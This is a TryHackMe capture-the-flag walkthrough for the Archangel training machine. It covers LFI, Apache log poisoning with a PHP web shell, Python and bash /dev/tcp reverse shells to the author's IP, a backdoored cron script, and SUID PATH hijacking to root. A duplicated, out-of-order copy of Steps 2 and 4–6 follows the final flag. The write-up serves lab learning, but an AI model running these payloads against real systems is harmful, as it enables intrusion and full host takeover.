# Archangel — TryHackMe Writeup

**Challenge:** Archangel  
**Category:** Linux  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** tryhackme.com/room/archangel  
**Target OS:** Linux (Ubuntu)  
**Writeup by:** zham  
**Tags:** linux  

---

## Description

“A well known security solutions company seems to be doing some testing on their live machine. Best time to exploit it.”

A Linux web machine that involves finding a hidden virtual hostname, exploiting a Local File Inclusion vulnerability, poisoning Apache logs to get a reverse shell, abusing a cron job for horizontal privilege escalation, and finally using a SUID binary with PATH hijacking to get root.

## Background Knowledge (Read This First!)

### What is Virtual Hosting?

A single web server can serve multiple websites depending on what hostname you use to reach it. When you visit an IP directly, the server shows its default page. But if you use a specific hostname like mafialive.thm, it can show a completely different site. This is called virtual hosting and it is very common.

To make your computer resolve a custom hostname to an IP, you add it to /etc/hosts. That file is checked before DNS, so your machine will know exactly where to send the request.

### What is LFI?

Local File Inclusion happens when a web application includes a file based on user input without properly validating it. If the ?view= parameter takes a file path and includes it, you can sometimes trick it into reading files it was never meant to expose — like config files, logs, or source code.

### What is Log Poisoning?

Apache saves every HTTP request to an access log at /var/log/apache2/access.log. That log includes the User-Agent header — the field that tells the server what browser you are using. If you set your User-Agent to PHP code, that code gets written into the log file. Then if you use LFI to include the log file, the PHP interpreter executes your injected code. That is log poisoning.

### What is a Reverse Shell?

Instead of connecting to the target machine, you make the target connect back to you. You start a listener on your Kali first, then send a payload that tells the server to reach out to your IP and port. This bypasses most firewall rules because the connection originates from inside.

### What is a Cron Job?

A cron job is a scheduled task that runs automatically at set intervals. System administrators use cron to automate things like backups or cleanup scripts. If a cron job runs as a more privileged user and the script it executes is writable by you, you can modify that script to run your own commands as that privileged user.

### What is PATH Hijacking?

When Linux runs a command like cp, it searches through directories listed in the PATH environment variable in order — left to right — until it finds a match. If a SUID binary calls cp without using the full path /bin/cp, you can create a fake cp in a directory you control, put that directory first in PATH, and Linux will run your fake version instead. Since the binary has SUID, your fake command runs with elevated privileges.

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: nmap, curl, gobuster, nc

## All Flags Summary

| Flag | Location | Value |
|---|---|---|
| Hostname | Email in page source | mafialive.thm |
| Flag 1 | Visiting http://mafialive.thm | thm{f0und_th3_r1ght_h0st_n4m3} |
| Page under dev | Gobuster scan | test.php |
| Flag 2 | PHP filter LFI → base64 decode | thm{explo1t1ng_lf1} |
| User Flag | /home/archangel/user.txt | thm{lf1_t0_rc3_1s_tr1cky} |
| User 2 Flag | /home/archangel/secret/user2.txt | thm{h0r1zont4l_pr1v1l3g3_2sc4ll4t10n_us1ng_cr0n} |
| Root Flag | /root/root.txt | thm{p4th_v4r1abl3_expl01tat1ion_f0r_v3rt1c4l_pr1v1l3g3_3sc4ll4t10n} |

## Attack Chain Summary

```bash
Nmap → port 80 (Apache) + port 22 (SSH)
   |
curl IP → find email → hostname: mafialive.thm
   |
Add to /etc/hosts → visit mafialive.thm → Flag 1
   |
Gobuster → find test.php (page under development)
   |
PHP filter LFI → base64 decode source → Flag 2 in comment
   |
Log Poisoning → inject PHP in User-Agent → stored in access.log
   |
LFI + log → RCE as www-data → reverse shell
   |
/etc/crontab → helloworld.sh runs as archangel every minute
   |
helloworld.sh is world-writable → inject reverse shell
   |
Shell as archangel → User 2 Flag
   |
SUID backup binary → calls cp without full path
   |
PATH hijack → fake cp in /tmp → run backup → ROOT
   |
cat /root/root.txt → Root Flag
```

## Tools Used

| Tool | Purpose |
|---|---|
| nmap | Scan for open ports and services |
| curl | Send HTTP requests, read web pages |
| gobuster | Brute force hidden files and directories |
| nc | Listen for incoming reverse shell connections |
| base64 | Decode the PHP source code from LFI output |

## Key Takeaways

- **Always read the page source** — hostnames, emails, and hints are often hidden in HTML or contact details
- **Gobuster finds hidden pages** — always scan with -x php on PHP sites
- **PHP filter bypasses execution** — php://filter/convert.base64-encode lets you read PHP source without running it
- **Log poisoning is two steps** — first inject PHP into the log via User-Agent, then trigger it via LFI
- **World-writable cron scripts are dangerous** — -rwxrwxrwx on a cron script means any user can hijack it
- **SUID + relative paths = PATH hijack** — always run strings on SUID binaries to check for commands without full paths
- **Use****>>****not****>****when appending** — >> adds to the file, > wipes everything first
- **The****-g****flag in curl** — needed when a URL contains [] brackets so curl does not treat them as a range
- **Upgrade your shell** — always run python3 -c 'import pty;pty.spawn("/bin/bash")' after getting a basic shell

## Step 1: Connect to TryHackMe VPN

Before doing anything I connect to the TryHackMe VPN so I can reach the target machine.

![Terminal session showing the solve](assets/Archangel/session.png)

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ sudo openvpn ap-south-1-mimikatzhi-regular.ovpn
```

I wait until I see:

```bash
Initialization Sequence Completed
```

I keep this terminal open and open a new one for the rest of the work.

## Step 2: Scan the Target

I run Nmap to find out what ports are open and what services are running.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ nmap -sV -sC 10.48.177.215
Starting Nmap 7.94
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.29
```

Port 80 has a website running and port 22 has SSH. I start with the website.

## Step 3: Find the Hidden Hostname

I pull the source of the main page and search for anything that looks like a domain name.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl http://10.48.177.215 | grep -i "mail"
<strong>Send us a mail:</strong> support@mafialive.thm
```

The email address gives away the hostname: mafialive.thm. I add it to /etc/hosts so my machine knows to point that hostname at the target IP.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ sudo nano /etc/hosts
```

I add this line at the bottom:

```bash
10.48.177.215    mafialive.thm
```

I save with Ctrl+O, press Enter, then Ctrl+X to exit. Now I visit the hostname.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl http://mafialive.thm
<h1>UNDER DEVELOPMENT</h1>
thm{f0und_th3_r1ght_h0st_n4m3}
```

The hostname resolves to a completely different page than the default site. The flag is right there on the page.

**Hostname:****mafialive.thm** **FLAG 1:****thm{f0und_th3_r1ght_h0st_n4m3}**

## Step 4: Find the Hidden Page

I run Gobuster to brute force filenames against the site. I add -x php so it also tries every word with a .php extension, since the server is running PHP.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ gobuster dir -u http://mafialive.thm -w /usr/share/wordlists/dirb/common.txt -x php
/test.php    (Status: 200)
/robots.txt  (Status: 200)
```

Status 200 means the page exists. I visit test.php.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl http://mafialive.thm/test.php
```

The page says “Test Page. Not to be Deployed” and has a ?view= parameter. That is my LFI entry point.

**Page under development:****test.php**

## Step 5: Read the Source Code via PHP Filter

The ?view= parameter includes files. The filter only allows paths inside /var/www/html/development_testing/ but I can use a PHP filter wrapper to read source files as base64 instead of letting PHP execute them.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl "http://mafialive.thm/test.php?view=php://filter/convert.base64-encode/resource=/var/www/html/development_testing/test.php"
```

I get a long base64 string. I copy it and decode it.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ echo "CQo8IURPQ1RZ..." | base64 -d | grep -i flag
//FLAG: thm{explo1t1ng_lf1}
```

The flag was hidden as a PHP comment in the source code — it would never appear if PHP executed the file normally. The filter bypasses execution and lets me read the raw code.

**FLAG 2:****thm{explo1t1ng_lf1}**

## Step 6: Log Poisoning for Remote Code Execution

I have LFI and I know Apache logs are at /var/log/apache2/access.log. My plan is to inject PHP code into the log via the User-Agent header, then use LFI to include the log and trigger execution.

First I send a request with PHP code as my User-Agent. That code gets written into the log file.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl -s http://mafialive.thm/ -A "<?php system(\$_GET['cmd']); ?>"
```

Now I use LFI to include the log file and pass id as the cmd parameter. The path filter blocks ../.. so I use //..// instead — it does the same thing but the filter does not catch it.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl "http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//var/log/apache2/access.log&cmd=id"
```

Inside the log output I see:

```bash
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The PHP code I injected into the log is executing. I have remote code execution as www-data.

## Step 7: Get a Reverse Shell

I open a listener on port 4444 to catch the incoming connection.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ nc -lvnp 4444
```

In a new terminal I send the reverse shell payload. I use -g to stop curl from treating the brackets in the Python command as a range expression.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl -g "http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//var/log/apache2/access.log&cmd=python3+-c+'import+socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"192.168.250.115\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'"
```

Back in the listener terminal I see the connection come in.

```bash
connect to [192.168.250.115] from (UNKNOWN) [10.48.177.215]
/bin/sh: 0: can't access tty
$
```

I upgrade it to a proper interactive shell.

```bash
$ python3 -c 'import pty;pty.spawn("/bin/bash")'
www-data@ubuntu:/$
```

I navigate to the home directory and read the user flag.

```bash
www-data@ubuntu:/$ cd /home/archangel
www-data@ubuntu:/home/archangel$ cat user.txt
thm{lf1_t0_rc3_1s_tr1cky}
```

**User Flag:****thm{lf1_t0_rc3_1s_tr1cky}**

## Step 8: Horizontal Privilege Escalation via Cron Job

I check the crontab to see what scheduled tasks are running.

```bash
www-data@ubuntu:/home/archangel$ cat /etc/crontab
*/1 * * * *   archangel /opt/helloworld.sh
```

Every minute the system runs /opt/helloworld.sh as the user archangel. I check the permissions on that file.

```bash
www-data@ubuntu:/home/archangel$ ls -la /opt/helloworld.sh
-rwxrwxrwx 1 archangel archangel /opt/helloworld.sh
```

Every user on the system can read, write, and execute it. I append a reverse shell to the script. I use >> to append so I do not overwrite the existing content and break the script.

```bash
www-data@ubuntu:/home/archangel$ echo "bash -i >& /dev/tcp/192.168.250.115/5555 0>&1" >> /opt/helloworld.sh
```

I start a new listener on port 5555 in a fresh terminal on my Kali.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ nc -lvnp 5555
```

I wait up to one minute for the cron job to fire. When it does:

```bash
connect to [192.168.250.115] from (UNKNOWN) [10.48.177.215]
archangel@ubuntu:~$
```

I read the second user flag.

```bash
archangel@ubuntu:~$ cat /home/archangel/secret/user2.txt
thm{h0r1zont4l_pr1v1l3g3_2sc4ll4t10n_us1ng_cr0n}
```

**User 2 Flag:****thm{h0r1zont4l_pr1v1l3g3_2sc4ll4t10n_us1ng_cr0n}**

## Step 9: Vertical Privilege Escalation via PATH Hijacking

I look for SUID binaries — programs that run with the permissions of their owner regardless of who executes them.

```bash
archangel@ubuntu:~$ find / -perm -4000 -type f 2>/dev/null
/home/archangel/secret/backup
```

That one is unusual. I run strings on it to see what commands it calls internally.

```bash
archangel@ubuntu:~$ strings /home/archangel/secret/backup
```

One line stands out:

```bash
cp /home/user/archangel/myfiles/* /opt/backupfiles
```

It calls cp without the full path. It does not say /bin/cp — just cp. That means Linux will search PATH for it. Since the binary runs as root, whatever cp resolves to will run as root.

I create a fake cp in /tmp that spawns a bash shell, make it executable, and put /tmp at the front of PATH.

```bash
archangel@ubuntu:~$ cd /tmp
archangel@ubuntu:/tmp$ echo "/bin/bash -p" > cp
archangel@ubuntu:/tmp$ chmod +x cp
archangel@ubuntu:/tmp$ export PATH=/tmp:$PATH
```

Now I run the SUID binary.

```bash
archangel@ubuntu:/tmp$ /home/archangel/secret/backup
root@ubuntu:/tmp# whoami
root
```

I read the root flag.

```bash
root@ubuntu:/tmp# cat /root/root.txt
thm{p4th_v4r1abl3_expl01tat1ion_f0r_v3rt1c4l_pr1v1l3g3_3sc4ll4t10n}
```

**Root Flag:****thm{p4th_v4r1abl3_expl01tat1ion_f0r_v3rt1c4l_pr1v1l3g3_3sc4ll4t10n}**

## Step 2: Scan the Target (Nmap)

**What is Nmap?** Nmap is a tool that scans a target IP to find out which ports (services) are open. Think of it like knocking on every door in a building to see which ones open.

```bash
nmap -sV -sC 10.48.177.215
```

**Result:**
```
22/tcp open  ssh     OpenSSH 7.6p1
80/tcp open  http    Apache httpd 2.4.29
```

**What we found:**
- Port 80 — A website is running (HTTP)
- Port 22 — SSH is open (for later when we get credentials)

---

## Step 4: Find the Hidden Page (Gobuster)

**What is Gobuster?** It's a tool that tries thousands of common filenames against a website to find hidden pages. Like trying every key on a keyring to see which doors open.

```bash
gobuster dir -u http://mafialive.thm -w /usr/share/wordlists/dirb/common.txt -x php
```

**What the flags mean:**
- `dir` — directory/file bruteforce mode
- `-u` — the target URL
- `-w` — the wordlist (list of filenames to try)
- `-x php` — also try every word with `.php` extension

**Result:**
```
/test.php    (Status: 200)
/robots.txt  (Status: 200)
```

Status 200 means the page EXISTS. `test.php` is our target!

Visit it:
```bash
curl http://mafialive.thm/test.php
```

It shows a page that says "Test Page. Not to be Deployed" — exactly what the question asked for!

✅ **Page under development: `test.php`**

---

## Step 5: Exploit LFI to Read test.php Source Code

**What is LFI?** The page has a `?view=` parameter that includes files. It's supposed to only include files inside `/var/www/html/development_testing/` but we can trick it.

The URL looks like:
```
http://mafialive.thm/test.php?view=/var/www/html/development_testing/mrrobot.php
```

We use a **PHP filter wrapper** to read the source code of `test.php` itself. Without the filter, PHP would just execute the file. The filter converts it to base64 first so PHP can't run it — we just see the raw code.

```bash
curl "http://mafialive.thm/test.php?view=php://filter/convert.base64-encode/resource=/var/www/html/development_testing/test.php"
```

This outputs a base64 blob. Decode it and grep for the flag:

```bash
echo "CQo8IURPQ1RZ....(base64 blob)" | base64 -d | grep -i flag
```

**Result:**
```php
//FLAG: thm{explo1t1ng_lf1}
```

The flag was hidden as a PHP comment inside the source code — only visible when you read the raw source!

✅ **FLAG 2: `thm{explo1t1ng_lf1}`**

---

## Step 6: LFI + Log Poisoning = Remote Code Execution

**The Plan:**
1. Apache saves every visitor's request in a log file at `/var/log/apache2/access.log`
2. The log saves the **User-Agent** (the browser name) of every visitor
3. We send a request with PHP code as our User-Agent — it gets saved in the log
4. We use LFI to include the log file — PHP executes our injected code!

**Step 1 — Inject PHP into the log:**
```bash
curl -s http://mafialive.thm/ -A "<?php system(\$_GET['cmd']); ?>"
```
`-A` sets the User-Agent. We're putting PHP code in there!

**Step 2 — Verify RCE by reading the log via LFI:**
```bash
curl "http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//var/log/apache2/access.log&cmd=id"
```

**Why the weird path?** The LFI filter blocks `../..` but allows `//..//` — same thing, different way to write it!

**Result (inside the log output):**
```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

We have Remote Code Execution as `www-data`! 🎯

---
